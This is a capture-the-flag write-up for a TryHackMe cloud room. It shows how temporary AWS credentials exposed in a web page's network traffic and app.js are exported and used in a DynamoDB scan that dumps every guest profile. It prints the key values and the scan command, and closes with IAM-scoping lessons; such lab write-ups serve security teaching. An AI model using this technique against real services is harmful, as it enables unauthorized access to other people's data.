# HACKER HOLIDAYS: Complimentary

**Platform:** TryHackMe — Hacker Holidays 2026 | **Published:** Aug 8, 2026

## Challenge

A room built around a cloud (AWS) infrastructure. Use the provided access to find the flag.

## Solution

Accessing the AWS-hosted link lands on a "free wellness dashboard" page. The room's itinerary hints "your credential [is] behind the scene," pointing at the network requests the page makes.

Opening DevTools → Network and refreshing turns up a response containing an `AccessKeyId` and `SecretKey` — but no indication of which server/table to query with them. Checking the page's source reveals an `app.js` file with the missing pieces:

```bash
export AWS_ACCESS_KEY_ID="ASIAU2VYTBGYBA6USX4S"
export AWS_SECRET_ACCESS_KEY="h5V+OFUSukgx96aG9DGYC/gK2LV6sEet1ssOQi0R"
export AWS_SESSION_TOKEN="<session token>"
export AWS_DEFAULT_REGION="us-east-1"

aws dynamodb scan --table-name complimentary-GuestWellnessProfiles
```

Running the scan returns every guest record in the table — not just the current user's own profile. One entry, for `Guest VIP-042`, contains the flag directly in its notes field:

```json
{
  "password": {"S": "escalation_only"},
  "location": {"S": "25.2048,55.2708"},
  "notes": {"S": "If you're reading this, the wellness app's guest role can read every profile, not just its own. THM{fr33_app_fr33_d4t4!}"},
  "guest_id": {"S": "guest-vip-042"},
  "email": {"S": "vip042@hackerholidays.thm"},
  "phone": {"S": "+1-555-0100"},
  "name": {"S": "Guest VIP-042"}
}
```

## Flag

```
THM{fr33_app_fr33_d4t4!}
```

## Key Takeaways

- Temporary AWS credentials handed to a "guest" role in the browser are still real credentials — always check what they're scoped to actually reach.
- An IAM policy that grants table-wide `Scan` instead of row-level access (scoped to the calling user) leaks every other user's data.
